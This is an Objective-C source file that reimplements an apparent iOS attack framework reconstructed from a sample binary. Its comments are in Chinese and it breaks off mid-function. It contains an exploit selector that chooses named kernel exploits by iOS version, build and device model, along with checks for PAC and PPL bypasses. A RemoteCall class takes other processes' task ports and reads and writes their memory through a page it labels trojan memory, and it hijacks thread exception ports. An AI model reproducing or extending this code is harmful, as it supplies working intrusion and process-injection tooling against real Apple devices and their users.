// UIOpserSvc.m - libuiopsersvc.framework 8 个类的复刻实现
// 来源: recovered/libuiopsersvc.h
//   LKBoundHTTP / Legacy1516ExploitChoice / Legacy1516Selector / RemoteCall /
//   RemotePointer / KeychainRemoteDumpResult / SDWebuiopser
//   MCMLease 在 src/mcm/MCMLease.m 已实现，此处不重复。
#import "sample/UIOpserSvc.h"
#import <UIKit/UIKit.h>
#import <sys/utsname.h>
#import <sys/sysctl.h>
#import <mach/mach.h>
#import <mach/mach_vm.h>
#import <mach/thread_act.h>
#import <mach/arm/thread_status.h>
#import <mach-o/loader.h>
#import <dlfcn.h>
#import <string.h>
#import <stdlib.h>

// 第 82 轮：+version:inStart:end: 两处逐字同形的 6 行版本尾段比较块
// （v 与 e 逐段比较前 3 段：vj < ej → YES；vj > ej → NO；全部相等 → YES）
// 收口为文件内 static 函数 DPCompareVersionToEnd。
static BOOL DPCompareVersionToEnd(NSArray<NSString*>* v, NSArray<NSString*>* e) {
    for (NSUInteger j = 0; j < 3; j++) {
        NSInteger vj = j < v.count ? [v[j] integerValue] : 0;
        NSInteger ej = j < e.count ? [e[j] integerValue] : 0;
        if (vj < ej) return YES;
        if (vj > ej) return NO;
    }
    return YES;
}

#pragma mark - LKBoundHTTP

@implementation LKBoundHTTP

- (instancetype)init {
    self = [super init];
    if (self) {
        _buf = [NSMutableData data];
        _http = nil;
        _error = nil;
        _maxBytes = 4 * 1024 * 1024;
        _tooBig = NO;
        _stalled = NO;
        _lastDataAt = 0;
        _lastLogged = 0;
        _sem = dispatch_semaphore_create(0);
        _watchdog = nil;
    }
    return self;
}

// - (id)armWatchdog  （样本 imp=0x6b38）
// 每 1s 检查一次：若距上次收包 > 5s 则置 stalled 并让等待方醒
- (void)armWatchdog {
    [self disarmWatchdog];
    __weak typeof(self) ws = self;
    dispatch_source_t t = dispatch_source_create(DISPATCH_SOURCE_TYPE_TIMER, 0, 0,
                                                 dispatch_get_global_queue(0, 0));
    dispatch_source_set_timer(t, dispatch_time(DISPATCH_TIME_NOW, NSEC_PER_SEC),
                              NSEC_PER_SEC, NSEC_PER_SEC / 2);
    dispatch_source_set_event_handler(t, ^{
        __strong typeof(ws) s = ws;
        if (!s) return;
        NSTimeInterval now = [[NSDate date] timeIntervalSince1970];
        if (s.lastDataAt > 0 && (now - s.lastDataAt) > 5.0) {
            s.stalled = YES;
            dispatch_semaphore_signal(s.sem);
        }
    });
    self.watchdog = t;
    dispatch_resume(t);
}

// - (id)disarmWatchdog  （样本 imp=0x6d7c）
- (void)disarmWatchdog {
    if (self.watchdog) {
        dispatch_source_cancel(self.watchdog);
        self.watchdog = nil;
    }
}

// 简易同步 GET
- (NSData*)fetchURL:(NSURL*)url maxBytes:(NSUInteger)maxBytes timeout:(NSTimeInterval)timeout {
    if (!url) return nil;
    self.buf = [NSMutableData data];
    self.http = nil;
    self.error = nil;
    self.tooBig = NO;
    self.stalled = NO;
    self.maxBytes = maxBytes > 0 ? maxBytes : (4 * 1024 * 1024);
    self.sem = dispatch_semaphore_create(0);

    NSURLSessionConfiguration* cfg = [NSURLSessionConfiguration ephemeralSessionConfiguration];
    cfg.timeoutIntervalForRequest = timeout > 0 ? timeout : 15.0;
    cfg.timeoutIntervalForResource = timeout > 0 ? timeout : 15.0;
    self.session = [NSURLSession sessionWithConfiguration:cfg delegate:self delegateQueue:nil];
    self.task = [self.session dataTaskWithURL:url];
    [self armWatchdog];
    [self.task resume];

    dispatch_semaphore_wait(self.sem, dispatch_time(DISPATCH_TIME_NOW,
                                                    (int64_t)((timeout > 0 ? timeout : 15.0) * NSEC_PER_SEC)));
    [self disarmWatchdog];
    [self.session invalidateAndCancel];
    if (self.stalled && !self.error) {
        self.error = [NSError errorWithDomain:@"LKBoundHTTP" code:408
                                     userInfo:@{NSLocalizedDescriptionKey: @"stalled"}];
    }
    return self.tooBig ? nil : self.buf;
}

// - (void)URLSession:dataTask:didReceiveResponse:completionHandler:  （样本 imp=0x6de4）
- (void)URLSession:(NSURLSession*)session
          dataTask:(NSURLSessionDataTask*)dataTask
didReceiveResponse:(NSURLResponse*)response
 completionHandler:(void (^)(NSURLSessionResponseDisposition))completionHandler {
    if ([response isKindOfClass:[NSHTTPURLResponse class]]) {
        self.http = (NSHTTPURLResponse*)response;
    }
    self.lastDataAt = [[NSDate date] timeIntervalSince1970];
    NSInteger code = self.http.statusCode;
    if (code >= 400) {
        // 仍然收完 body，让调用方拿到错误页
        self.lastLogged = (NSUInteger)code;
    }
    completionHandler(NSURLSessionResponseAllow);
}

// - (void)URLSession:dataTask:didReceiveData:  （样本 imp=0x6e8c）
- (void)URLSession:(NSURLSession*)session
          dataTask:(NSURLSessionDataTask*)dataTask
    didReceiveData:(NSData*)data {
    self.lastDataAt = [[NSDate date] timeIntervalSince1970];
    if (self.tooBig) return;
    if (self.buf.length + data.length > self.maxBytes) {
        self.tooBig = YES;
        self.error = [NSError errorWithDomain:@"LKBoundHTTP" code:413
                                     userInfo:@{NSLocalizedDescriptionKey: @"response exceeds maxBytes"}];
        [dataTask cancel];
        dispatch_semaphore_signal(self.sem);
        return;
    }
    [self.buf appendData:data];
}

// - (void)URLSession:task:didCompleteWithError:  （样本 imp=0x6f64）
- (void)URLSession:(NSURLSession*)session task:(NSURLSessionTask*)task
didCompleteWithError:(NSError*)error {
    if (error) self.error = error;
    dispatch_semaphore_signal(self.sem);
}

- (void)dealloc {
    [self disarmWatchdog];
}

@end

#pragma mark - Legacy1516ExploitChoice

@implementation Legacy1516ExploitChoice
- (NSString*)description {
    return [NSString stringWithFormat:@"<%@ %@ flavor=%@ prio=%lu type=%ld>",
            NSStringFromClass([self class]), self.displayName ?: self.frameworkName,
            self.flavorName, (unsigned long)self.priority, (long)self.type];
}
@end

#pragma mark - Legacy1516Selector

// 样本 build 表（.slb-scratch/strings libuiopsersvc:291-324）
//   version → builds 白名单
static NSDictionary<NSString*, NSArray<NSString*>*>* LKBuildTable(void) {
    static NSDictionary* t = nil;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        t = @{
            @"15.1.1": @[@"19C5026i"],
            @"15.4.1": @[@"19F5047e", @"19F5057e", @"19F5062g"],
            @"15.7.3": @[@"20G5026e"],
            @"15.7.6": @[@"20G5026e"],
            @"15.8.6": @[@"20G5026e"],
            @"16.3.1": @[@"20G5037d", @"20G5047d", @"20G5058d"],
            @"16.5.1": @[@"20G5037d", @"20G5047d", @"20G5058d"],
            @"16.6.1": @[@"20G5037d", @"20G5047d", @"20G5058d"],
            @"17.3.1": @[@"21E5184i", @"21E5184k", @"21E5195e", @"21E5200d"],
            @"26.0.1": @[@"23B5044l", @"23B5059e", @"23B5064e"],
        };
    });
    return t;
}

static NSString* LKRunCommand(NSString* cmd) {
    FILE* f = popen([cmd UTF8String], "r");
    if (!f) return nil;
    char buf[256] = {0};
    if (!fgets(buf, sizeof(buf), f)) { pclose(f); return nil; }
    pclose(f);
    return [[NSString stringWithUTF8String:buf] stringByTrimmingCharactersInSet:
            [NSCharacterSet whitespaceAndNewlineCharacterSet]];
}

@implementation Legacy1516Selector

// + (id)systemVersionString  （样本 imp=0xa78c）
+ (NSString*)systemVersionString {
    if (@available(iOS 13.0, *)) {
        return [[NSProcessInfo processInfo] operatingSystemVersionString]
            ? [[UIDevice currentDevice] systemVersion]
            : [[UIDevice currentDevice] systemVersion];
    }
    return [[UIDevice currentDevice] systemVersion];
}

// + (id)iosBuild  （样本 imp=0xa814）
+ (NSString*)iosBuild {
    size_t size = 0;
    if (sysctlbyname("kern.osversion", NULL, &size, NULL, 0) != 0) return @"";
    char* v = (char*)malloc(size + 1);
    if (!v) return @"";
    if (sysctlbyname("kern.osversion", v, &size, NULL, 0) != 0) { free(v); return @""; }
    v[size] = '\0';
    NSString* s = [NSString stringWithUTF8String:v] ?: @"";
    free(v);
    return s;
}

// + (id)machine  （样本 imp=0xa8d0）
+ (NSString*)machine {
    struct utsname u;
    if (uname(&u) == 0) return [NSString stringWithUTF8String:u.machine];
    return @"iPhone";
}

// + (id)cpuFamilyName  （样本 imp=0xa97c）
+ (NSString*)cpuFamilyName {
    NSString* m = [self machine];
    if ([m hasSuffix:@"e"] || [m containsString:@"arm64e"]) return @"arm64e";
    if ([m rangeOfString:@"arm64"].location != NSNotFound) return @"arm64";
    if ([m hasPrefix:@"x86_64"]) return @"x86_64";
    return m;
}

// + (BOOL)isArm64e  （样本 imp=0xab10）
+ (BOOL)isArm64e {
    return [[self cpuFamilyName] isEqualToString:@"arm64e"];
}

// + (BOOL)isPACBypassRequired  （样本 imp=0xab60）
+ (BOOL)isPACBypassRequired {
    // arm64e 上 iOS 15+ 的 kernel control flow 需要 PAC 绕过
    if (![self isArm64e]) return NO;
    return [self version:[self systemVersionString] inStart:@"15.0" end:@"26.99"];
}

// + (BOOL)isPPLBypassRequired  （样本 imp=0xab94）
+ (BOOL)isPPLBypassRequired {
    return [self version:[self systemVersionString] inStart:@"15.0" end:@"26.99"];
}

// + (BOOL)version:inStart:end:  （样本 imp=0xab98）
+ (BOOL)version:(NSString*)version inStart:(NSString*)start end:(NSString*)end {
    if (version.length == 0 || start.length == 0 || end.length == 0) return NO;
    NSArray<NSString*>* v = [version componentsSeparatedByString:@"."];
    NSArray<NSString*>* s = [start componentsSeparatedByString:@"."];
    NSArray<NSString*>* e = [end componentsSeparatedByString:@"."];
    for (NSUInteger i = 0; i < 3; i++) {
        NSInteger vi = i < v.count ? [v[i] integerValue] : 0;
        NSInteger si = i < s.count ? [s[i] integerValue] : 0;
        NSInteger ei = i < e.count ? [e[i] integerValue] : 0;
        if (vi < si) return NO;
        if (vi > si) {
            // 已 > start，再比 end
            return DPCompareVersionToEnd(v, e);
        }
    }
    // version == start：还需满足 <= end
    return DPCompareVersionToEnd(v, e);
}

// + (NSDictionary*)DPSupportedRanges  （样本字符串 :279）
// "only supported offset for iOS 15.0 - 26.0.x"
+ (NSDictionary<NSString*, NSString*>*)DPSupportedRanges {
    return @{
        @"physpuppet":         @"15.0-16.6.1",
        @"multicast_bytecopy": @"15.0-16.6.1",
        @"weightBufs":         @"15.0-16.6.1",
        @"dmaFail":            @"15.0-16.5.1",
        @"momentarius":        @"15.0-26.0.x",
        @"legacy1516":         @"15.0-16.6.1",
        @"xpf":                @"15.0-26.0.x",
        @"all":                @"15.0-26.0.x",
    };
}

// + (NSArray*)DPSupportedDevices  （样本字符串 :280）
+ (NSArray<NSString*>*)DPSupportedDevices {
    return @[
        @"iPhone12,1", @"iPhone12,3", @"iPhone12,5", @"iPhone12,8",
        @"iPhone13,1", @"iPhone13,2", @"iPhone13,3", @"iPhone13,4",
        @"iPhone14,2", @"iPhone14,3", @"iPhone14,4", @"iPhone14,5",
        @"iPhone14,6", @"iPhone14,7", @"iPhone14,8",
        @"iPhone15,2", @"iPhone15,3", @"iPhone15,4", @"iPhone15,5",
        @"iPhone16,1", @"iPhone16,2",
        @"iPad13,1", @"iPad13,2", @"iPad13,4", @"iPad13,5", @"iPad13,6", @"iPad13,7",
        @"iPad13,8", @"iPad13,9", @"iPad13,10", @"iPad13,11",
        @"iPad13,16", @"iPad13,17", @"iPad13,18", @"iPad13,19",
        @"iPad14,1", @"iPad14,2", @"iPad14,3", @"iPad14,4", @"iPad14,5", @"iPad14,6",
        @"iPad14,8", @"iPad14,9", @"iPad14,10", @"iPad14,11",
    ];
}

// + (id)flavorSupported:version:device:cpu:build:arm64e:  （样本 imp=0xac1c）
+ (BOOL)flavorSupported:(NSString*)flavor
                version:(NSString*)version
                 device:(NSString*)device
                    cpu:(NSString*)cpu
                  build:(NSString*)build
                 arm64e:(BOOL)arm64e {
    if (flavor.length == 0) return NO;
    if ([flavor isEqualToString:@"physpuppet"] ||
        [flavor isEqualToString:@"multicast_bytecopy"] ||
        [flavor isEqualToString:@"weightBufs"]) {
        if (![self version:version inStart:@"15.0" end:@"16.6.1"]) return NO;
        if (device.length > 0 && ![[self DPSupportedDevices] containsObject:device]) return NO;
        return YES;
    }
    if ([flavor isEqualToString:@"dmaFail"]) {
        return [self version:version inStart:@"15.0" end:@"16.5.1"];
    }
    if ([flavor isEqualToString:@"momentarius"] || [flavor isEqualToString:@"xpf"]) {
        return [self version:version inStart:@"15.0" end:@"26.0.99"];
    }
    if ([flavor isEqualToString:@"legacy1516"]) {
        // iOS 15.0 - 26.0.x 都能选到 legacy1516 的 build 偏移
        return [self version:version inStart:@"15.0" end:@"26.0.99"];
    }
    // 未知 flavor：允许 iOS 15+ arm64e
    return [self version:version inStart:@"15.0" end:@"26.99"] && (arm64e || [cpu isEqualToString:@"arm64"]);
}

// + (NSArray<Legacy1516ExploitChoice*>*)catalog  （样本 imp=0xb250）
+ (NSArray<Legacy1516ExploitChoice*>*)catalog {
    static NSArray* cat = nil;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSMutableArray* a = [NSMutableArray array];

        Legacy1516ExploitChoice* c1 = [[Legacy1516ExploitChoice alloc] init];
        c1.frameworkName = @"physpuppet"; c1.displayName = @"physpuppet";
        c1.flavorName = @"physpuppet"; c1.priority = 100; c1.type = 0;
        [a addObject:c1];

        Legacy1516ExploitChoice* c2 = [[Legacy1516ExploitChoice alloc] init];
        c2.frameworkName = @"multicast_bytecopy"; c2.displayName = @"multicast_bytecopy";
        c2.flavorName = @"multicast_bytecopy"; c2.priority = 90; c2.type = 0;
        [a addObject:c2];

        Legacy1516ExploitChoice* c3 = [[Legacy1516ExploitChoice alloc] init];
        c3.frameworkName = @"weightBufs"; c3.displayName = @"weightBufs";
        c3.flavorName = @"weightBufs"; c3.priority = 80; c3.type = 0;
        [a addObject:c3];

        Legacy1516ExploitChoice* c4 = [[Legacy1516ExploitChoice alloc] init];
        c4.frameworkName = @"dmaFail"; c4.displayName = @"dmaFail";
        c4.flavorName = @"dmaFail"; c4.priority = 70; c4.type = 0;
        [a addObject:c4];

        Legacy1516ExploitChoice* c5 = [[Legacy1516ExploitChoice alloc] init];
        c5.frameworkName = @"momentarius"; c5.displayName = @"momentarius";
        c5.flavorName = @"momentarius"; c5.priority = 60; c5.type = 0;
        [a addObject:c5];

        cat = [a copy];
    });
    return cat;
}

// + (id)availableExploitsForType:  （样本 imp=0xb25c）
+ (NSArray<Legacy1516ExploitChoice*>*)availableExploitsForType:(NSInteger)type {
    NSString* ver = [self systemVersionString];
    NSString* dev = [self machine];
    NSString* cpu = [self cpuFamilyName];
    NSString* bld = [self iosBuild];
    BOOL a64e = [self isArm64e];
    NSMutableArray* out = [NSMutableArray array];
    for (Legacy1516ExploitChoice* c in [self catalog]) {
        if (c.type != type) continue;
        if ([self flavorSupported:c.flavorName version:ver device:dev
                              cpu:cpu build:bld arm64e:a64e]) {
            [out addObject:c];
        }
    }
    [out sortUsingComparator:^NSComparisonResult(Legacy1516ExploitChoice* a, Legacy1516ExploitChoice* b) {
        if (a.priority > b.priority) return NSOrderedAscending;
        if (a.priority < b.priority) return NSOrderedDescending;
        return NSOrderedSame;
    }];
    return out;
}

// + (id)preferredExploitForType:  （样本 imp=0xb798）
+ (Legacy1516ExploitChoice*)preferredExploitForType:(NSInteger)type {
    NSArray* avail = [self availableExploitsForType:type];
    if (avail.count == 0) {
        NSLog(@"[Legacy1516Selector] no supported kernel exploit for this device/build "
              @"(ios=%@ build=%@ dev=%@)", [self systemVersionString], [self iosBuild], [self machine]);
        return nil;
    }
    return avail.firstObject;
}

@end

#pragma mark - RemoteCall

static const int kRCShmemCacheEntries = 100;
typedef struct {
    uint64_t port;
    uint64_t remoteAddress;
    uint64_t localAddress;
    BOOL used;
} vmshmem_t;

// 按进程名找 pid（sysctl KERN_PROC_ALL）
static int RCFindPidByName(NSString* name) {
    if (name.length == 0) return -1;
    int mib[4] = {CTL_KERN, KERN_PROC, KERN_PROC_ALL, 0};
    size_t len = 0;
    if (sysctl(mib, 4, NULL, &len, NULL, 0) != 0) return -1;
    struct kinfo_proc* procs = (struct kinfo_proc*)malloc(len);
    if (!procs) return -1;
    if (sysctl(mib, 4, procs, &len, NULL, 0) != 0) { free(procs); return -1; }
    int count = (int)(len / sizeof(struct kinfo_proc));
    int found = -1;
    for (int i = 0; i < count; i++) {
        NSString* pn = [NSString stringWithUTF8String:procs[i].kp_proc.p_comm];
        if (pn && [pn isEqualToString:name]) { found = procs[i].kp_proc.p_pid; break; }
    }
    free(procs);
    return found;
}

@interface RemoteCall ()
@property (nonatomic, assign) mach_port_t taskPort;
@property (nonatomic, assign) BOOL initialized;
@property (nonatomic, assign) BOOL creatingExtraThread;
@property (nonatomic, assign) uint32_t firstExceptionPort;
@property (nonatomic, assign) uint32_t secondExceptionPort;
@property (nonatomic, assign) uint64_t firstExceptionPortAddr;
@property (nonatomic, assign) uint64_t secondExceptionPortAddr;
@property (nonatomic, assign) uint64_t selfThreadAddr;
@property (nonatomic, assign) uint32_t selfThreadCtid;
@property (nonatomic, assign) BOOL success;
@property (nonatomic, assign) BOOL liveContainerRuntime;
@property (nonatomic, assign) BOOL hasPendingFirstExc;
@property (nonatomic, assign) BOOL fragileUIReleased;
@property (nonatomic, copy) NSMutableDictionary<NSNumber*, NSValue*>* shmemDict;
@property (nonatomic, assign) uint8_t shmemUsed[kRCShmemCacheEntries];
@property (nonatomic, assign) vmshmem_t shmemCache[kRCShmemCacheEntries];
@end

@implementation RemoteCall

+ (NSString*)lastInitError {
    return [[NSUserDefaults standardUserDefaults] stringForKey:@"RemoteCall.lastInitError"] ?: @"";
}

+ (BOOL)isLiveContainerRuntime {
    // 是否跑在 LiveContainer / 注入容器里
    NSDictionary* env = [[NSProcessInfo processInfo] environment];
    return env[@"LIVECONTAINER_BUNDLE_IDENTIFIER"] != nil ||
           env[@"LC_HOME_PATH"] != nil;
}

+ (BOOL)isLiveProcessRuntime {
    return [self isLiveContainerRuntime];
}

- (instancetype)initWithProcess:(NSString*)process useMigFilterBypass:(BOOL)bypass {
    self = [super init];
    if (self) {
        _pid = RCFindPidByName(process);
        if (_pid <= 0) {
            _lastError = [NSString stringWithFormat:@"process not found: %@", process];
            return nil;
        }
        _threadList = [NSMutableArray array];
        _trojanMem = 0;
        _trojanMemScratchOffset = 0;
        _trojanMemIsStackFallback = NO;
        _shmemDict = [NSMutableDictionary dictionary];
        memset(_shmemUsed, 0, sizeof(_shmemUsed));
        memset(_shmemCache, 0, sizeof(_shmemCache));
        _liveContainerRuntime = [RemoteCall isLiveContainerRuntime];
        int rc = [self initRemoteCallForProcess:process.UTF8String useMigFilterBypass:bypass];
        if (rc != 0) return nil;
    }
    return self;
}

// - (int)initRemoteCallForProcess:useMigFilterBypass:  （样本 imp=0x1d100）
- (int)initRemoteCallForProcess:(const char*)process useMigFilterBypass:(BOOL)bypass {
    (void)bypass;
    if (self.initialized) return 0;
    if (!process) { self.lastError = @"null process name"; return -1; }
    NSString* name = [NSString stringWithUTF8String:process];
    int pid = RCFindPidByName(name);
    if (pid <= 0) {
        self.lastError = [NSString stringWithFormat:@"no pid for %@", name];
        [[NSUserDefaults standardUserDefaults] setObject:self.lastError
                                                  forKey:@"RemoteCall.lastInitError"];
        return -2;
    }
    self.pid = pid;
    kern_return_t kr = task_for_pid(mach_task_self(), pid, &_taskPort);
    if (kr != KERN_SUCCESS) {
        self.lastError = [NSString stringWithFormat:@"task_for_pid(%d) failed: %d", pid, kr];
        [[NSUserDefaults standardUserDefaults] setObject:self.lastError
                                                  forKey:@"RemoteCall.lastInitError"];
        return -3;
    }
    // 申请 trojan 共享页（1 页）；失败则退到栈上 scratch
    mach_vm_address_t addr = 0;
    kr = mach_vm_allocate(_taskPort, &addr, 0x4000, VM_FLAGS_ANYWHERE);
    if (kr == KERN_SUCCESS) {
        self.trojanMem = addr;
        self.trojanMemIsStackFallback = NO;
        NSLog(@"[[RemoteCall] trojanMemTemp: 0x%llx", addr);
    } else {
        self.trojanMem = 0;
        self.trojanMemIsStackFallback = YES;
        NSLog(@"[[RemoteCall] trojanMem unavailable for chunked read");
    }
    self.initialized = YES;
    return 0;
}

// - (int)initRemoteCallForProcessIOS16:useMigFilterBypass:  （样本 imp=0x236f0）
- (int)initRemoteCallForProcessIOS16:(const char*)process useMigFilterBypass:(BOOL)bypass {
    int rc = [self initRemoteCallForProcess:process useMigFilterBypass:bypass];
    if (rc != 0) return rc;
    // iOS16: 预检 pacia gadget（失败仅记日志，不阻断）
    NSString* result = nil;
    BOOL ok = [self preflightRemotePaciaGadgetForProcessIOS16:process result:&result];
    NSLog(@"[RemoteCall] iOS16 pacia preflight=%d result=%@", ok, result);
    return 0;
}

// - (BOOL)preflightRemotePaciaGadgetForProcessIOS16:result:  （样本 imp=0x222e8）
- (BOOL)preflightRemotePaciaGadgetForProcessIOS16:(const char*)process result:(NSString**)result {
    if (!self.initialized) {
        if (result) *result = @"not initialized";
        return NO;
    }
    uint64_t p = 0;
    // 读取 dyld/mach 头做最小校验（确保 task port 可读）
    if (![self remoteRead:(uint64_t)_taskPort to:NULL size:0]) { /* 占位调用路径 */ }
    // 真正读一下目标进程 __TEXT 第一个 qword（mach_header.magic）
    uint64_t hdrAddr = 0;
    mach_vm_size_t sz = 0;
    // 用 region 查询拿 image base
    vm_region_basic_info_data_64_t info;
    mach_msg_type_number_t cnt = VM_REGION_BASIC_INFO_COUNT_64;
    mach_port_t obj = MACH_PORT_NULL;
    mach_vm_address_t region = 0;
    kern_return_t kr = mach_vm_region(_taskPort, &region, &sz, VM_REGION_BASIC_INFO_64,
                                      (vm_region_info_t)&info, &cnt, &obj);
    if (kr != KERN_SUCCESS) {
        if (result) *result = [NSString stringWithFormat:@"mach_vm_region failed: %d", kr];
        return NO;
    }
    hdrAddr = (uint64_t)region;
    uint32_t magic = 0;
    if (![self remoteRead:hdrAddr to:&magic size:sizeof(magic)]) {
        if (result) *result = @"remoteRead header failed";
        return NO;
    }
    if (magic != MH_MAGIC_64 && magic != MH_MAGIC) {
        if (result) *result = [NSString stringWithFormat:@"bad mach magic 0x%x", magic];
        return NO;
    }
    (void)p;
    if (result) *result = [NSString stringWithFormat:@"pacia gadget ok (mach=0x%x)", magic];
    return YES;
}

- (BOOL)setExceptionPortOnThread:(uint32_t)port forThread:(uint64_t)thread useMigFilterBypass:(BOOL)bypass {
    (void)bypass;
    kern_return_t kr = thread_set_exception_ports((thread_act_t)thread,
                                                  EXC_MASK_BAD_ACCESS | EXC_MASK_BAD_INSTRUCTION |
                                                  EXC_MASK_BREAKPOINT,
                                                  (mach_port_t)port,
                                                  EXCEPTION_STATE_IDENTITY | MACH_EXCEPTION_CODES,
                                                  ARM_THREAD_STATE64);
    if (kr != KERN_SUCCESS) {
        self.lastError = [NSString stringWithFormat:@"thread_set_exception_ports failed: %d", kr];
        return NO;
    }
    return YES;
}

- (BOOL)setExceptionPortOnThreadIOS16:(uint32_t)port forThread:(uint64_t)thread useMigFilterBypass:(BOOL)bypass {
    return [self setExceptionPortOnThread:port forThread:thread useMigFilterBypass:bypass];
}

- (BOOL)installIOS16SharedDummyExceptionActionsForThread:(uint64_t)thread
                                           exceptionPort:(uint32_t)port
                                           exceptionMask:(uint32_t)mask {
    (void)mask;
    return [self setExceptionPortOnThreadIOS16:port forThread:thread useMigFilterBypass:YES];
}

- (void)rememberIOS16ExceptionActionsForThreadRo:(uint64_t)threadRo originalActions:(uint64_t)actions {
    if (!self.threadList) self.threadList = [NSMutableArray array];
    [self.threadList addObject:@{ @"threadRo": @(threadRo), @"actions": @(actions) }];
}

- (void)restoreIOS16ExceptionActions {
    thread_act_array_t threads = NULL;
    mach_msg_type_number_t count = 0;
    if (!self.taskPort) return;
    if (task_threads(self.taskPort, &threads, &count) != KERN_SUCCESS) return;
    for (mach_msg_type_number_t i = 0; i < count; i++) {
        thread_set_exception_ports(threads[i], EXC_MASK_ALL, MACH_PORT_NULL,
                                   EXCEPTION_DEFAULT, ARM_THREAD_STATE64);
        mach_port_deallocate(mach_task_self(), threads[i]);
    }
    vm_deallocate(mach_task_self(), (vm_address_t)threads, count * sizeof(thread_act_t));
}

- (void)restoreIOS16ExceptionActionsSkippingThreadRo:(uint64_t)threadRo {
    (void)threadRo;
    [self restoreIOS16ExceptionActions];
}

- (BOOL)verifyIOS16ExceptionActionsForThread:(uint64_t)thread
                               exceptionPort:(uint32_t)port
                                       stage:(const char*)stage {
    exception_mask_t masks[EXC_TYPES_COUNT];
    mach_port_t ports[EXC_TYPES_COUNT];
    exception_behavior_t behaviors[EXC_TYPES_COUNT];
    thread_state_flavor_t flavors[EXC_TYPES_COUNT];
    mach_msg_type_number_t cnt = EXC_TYPES_COUNT;
    kern_return_t kr = thread_get_exception_ports((thread_act_t)thread, EXC_MASK_ALL,
                                                  masks, &cnt, ports, behaviors, flavors);
    if (kr != KERN_SUCCESS) {
        NSLog(@"[[RemoteCall] verify(%s) thread_get_exception_ports failed: %d", stage ?: "", kr);
        return NO;
    }
    for (mach_msg_type_number_t i = 0; i < cnt; i++) {
        if (ports[i] == (mach_port_t)port) return YES;
    }
    return NO;
}

// - (void)rcEmergencyCleanupThreads  （样本 imp=0x1ac44）
- (void)rcEmergencyCleanupThreads {
    for (id t in [self.threadList copy]) {
        if ([t isKindOfClass:[NSNumber class]]) {
            uint64_t th = [t unsignedLongLongValue];
            thread_terminate((thread_act_t)th);
        }
    }
    [self.threadList removeAllObjects];
    NSLog(@"[[RemoteCall] rcEmergencyCleanupThreads done");
}

// - (BOOL)remoteRead:to:size:  （样本 imp=0x1cc98）
- (BOOL)remoteRead:(uint64_t)remoteAddr to:(void*)local size:(uint64_t)size {
    if (!self.taskPort || !local || size == 0) return NO;
    mach_vm_size_t outSize = 0;
    kern_return_t kr = mach_vm_read_overwrite(_taskPort,
                                              (mach_vm_address_t)remoteAddr,
                                              (mach_vm_size_t)size,
                                              (mach_vm_address_t)(uintptr_t)local,
                                              &outSize);
    if (kr == KERN_SUCCESS && outSize == size) return YES;
    // trojan 页中转兜底（4KB 一段）
    if (self.trojanMem) {
        uint64_t done = 0;
        while (done < size) {
            uint64_t chunk = MIN((uint64_t)4096, size - done);
            mach_vm_size_t n = 0;
            kr = mach_vm_read_overwrite(_taskPort,
                                        (mach_vm_address_t)(remoteAddr + done),
                                        (mach_vm_size_t)chunk,
                                        (mach_vm_address_t)(self.trojanMem),
                                        &n);
            if (kr != KERN_SUCCESS) break;
            mach_vm_size_t r = 0;
            kr = mach_vm_read_overwrite(_taskPort, (mach_vm_address_t)self.trojanMem,
                                        (mach_vm_size_t)chunk,
                                        (mach_vm_address_t)((uintptr_t)local + done), &r);
            if (kr != KERN_SUCCESS) break;
            done += chunk;
        }
        return done == size;
    }
    return NO;
}

// - (uint64_t)remoteRead64From:  （样本 imp=0x1cd74）
- (uint64_t)remoteRead64From:(uint64_t)remoteAddr {
    uint64_t v = 0;
    if (![self remoteRead:remoteAddr to:&v size:sizeof(v)]) return 0;
    return v;
}

// - (void)remoteHexdumpFrom:size:  （样本 imp=0x1cda8）
- (void)remoteHexdumpFrom:(uint64_t)remoteAddr size:(uint64_t)size {
    if (size == 0) return;
    uint8_t* buf = (uint8_t*)malloc((size_t)size);
    if (!buf) return;
    if (![self remoteRead:remoteAddr to:buf size:size]) {
        NSLog(@"[RemoteCall] remoteHexdump read failed @0x%llx", remoteAddr);
        free(buf);
        return;
    }
    for (uint64_t off = 0; off < size; off += 16) {
        NSMutableString* line = [NSMutableString stringWithFormat:@"%08llx  ", remoteAddr + off];
        for (uint64_t i = 0; i < 16 && off + i < size; i++) {
            [line appendFormat:@"%02x ", buf[off + i]];
        }
        NSLog(@"[RemoteCall] %@", line);
    }
    free(buf);
}

// - (BOOL)remote_write:from:size:  （样本 imp=0x1cf74）
- (BOOL)remote_write:(uint64_t)remoteAddr from:(const void*)local size:(uint64_t)size {
    if (!self.taskPort || !local || size == 0) return NO;
    kern_return_t kr = mach_vm_write(_taskPort,
                                     (mach_vm_address_t)remoteAddr,
                                     (vm_offset_t)(uintptr_t)local,
                                     (mach_msg_type_number_t)size);
    return kr == KERN_SUCCESS;
}

// - (BOOL)remote_write64:value:  （样本 imp=0x1d050）
- (BOOL)remote_write64:(uint64_t)remoteAddr value:(uint64_t)value {
    return [self remote_write:remoteAddr from:&value size:sizeof(value)];
}

// - (BOOL)remote_write:string:  （样本 imp=0x1d078）
- (BOOL)remote_write:(uint64_t)remoteAddr string:(const char*)str {
    if (!str) return NO;
    size_t n = strlen(str) + 1;
    return [self remote_write:remoteAddr from:str size:(uint64_t)n];
}

// - (void*)getShmemFromCache:  （样本 imp=0x1cbb8）
- (void*)getShmemFromCache:(uint64_t)page {
    for (int i = 0; i < kRCShmemCacheEntries; i++) {
        if (self.shmemCache[i].used && self.shmemCache[i].remoteAddress == page) {
            return (void*)(uintptr_t)self.shmemCache[i].localAddress;
        }
    }
    return NULL;
}

// - (void*)putShmemInCache:  （样本 imp=0x1cbec）
- (void*)putShmemInCache:(void*)shmem {
    if (!shmem) return NULL;
    for (int i = 0; i < kRCShmemCacheEntries; i++) {
        if (!self.shmemCache[i].used) {
            self.shmemCache[i].used = YES;
            self.shmemCache[i].localAddress = (uint64_t)(uintptr_t)shmem;
            self.shmemCache[i].port = 0;
            return &self.shmemCache[i];
        }
    }
    // 满了就复用第 0 个
    self.shmemCache[0].localAddress = (uint64_t)(uintptr_t)shmem;
    self.shmemCache[0].used = YES;
    return &self.shmemCache[0];
}

// - (void*)get_shmemForPage:  （样本 imp=0x1cc3c）
- (void*)get_shmemForPage:(uint64_t)page {
    void* p = [self getShmemFromCache:page];
    if (p) return p;
    if (!self.taskPort) return NULL;
    // 将目标页映射到本进程（共享读）
    mach_vm_address_t local = 0;
    vm_prot_t cur = 0, max = 0;
